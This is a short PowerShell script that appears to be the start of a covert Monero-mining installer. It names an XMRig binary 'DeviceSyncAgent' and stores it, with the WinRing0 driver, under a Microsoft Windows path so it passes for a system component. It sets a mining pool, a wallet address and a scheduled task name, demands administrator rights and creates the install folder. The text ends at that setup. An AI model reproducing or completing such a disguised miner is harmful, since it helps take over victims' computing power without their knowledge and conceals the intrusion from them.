$Global:CURRENT_NAME = "DeviceSyncAgent"
$Global:OLD_NAME = "SyncBrokerSvc"
$Global:CURRENT_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\DeviceSyncAgent"
$Global:OLD_DIR = "C:\ProgramData\Microsoft\Windows\DeviceSync\SyncBrokerSvc"
$Global:BaseDir = "C:\ProgramData\Microsoft\Windows\DeviceSync"
$Global:XmrigExe = "$Global:CURRENT_DIR\$($Global:CURRENT_NAME).exe"
$Global:SysDriver = "$Global:CURRENT_DIR\WinRing0x64.sys"
$Global:ConfigFile = "$Global:CURRENT_DIR\$($Global:CURRENT_NAME).json"
$Global:LogFile = "$Global:CURRENT_DIR\$($Global:CURRENT_NAME)_script.log"
$Global:MinerLogFile = "$Global:CURRENT_DIR\$($Global:CURRENT_NAME)_miner.log"
$Global:VersionFile = "$Global:CURRENT_DIR\version.txt"
$Global:WrapperPath = "$Global:CURRENT_DIR\wrapper.ps1"
$Global:TaskName = $Global:CURRENT_NAME
$Global:PoolUrl = "pool.supportxmr.com:3333"
$Global:Wallet = "43SJZs7C8v5Efa44nhxfwUWrQLVGyw4v8LnKeU2gtvwie6G1SBYG4AgdD5TGwmEEvm6iRHXuKjsVL2A1nyQWMBxJAccrdSM"
$ProgressPreference = "SilentlyContinue"
$ErrorActionPreference = "Stop"

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "Requires Administrator privileges" -ForegroundColor Red
    exit 1
}
if (-not (Test-Path $Global:CURRENT_DIR)) {
    New-Item -ItemType Directory -Path $Global:CURRENT_DIR -Force | Out-Null
}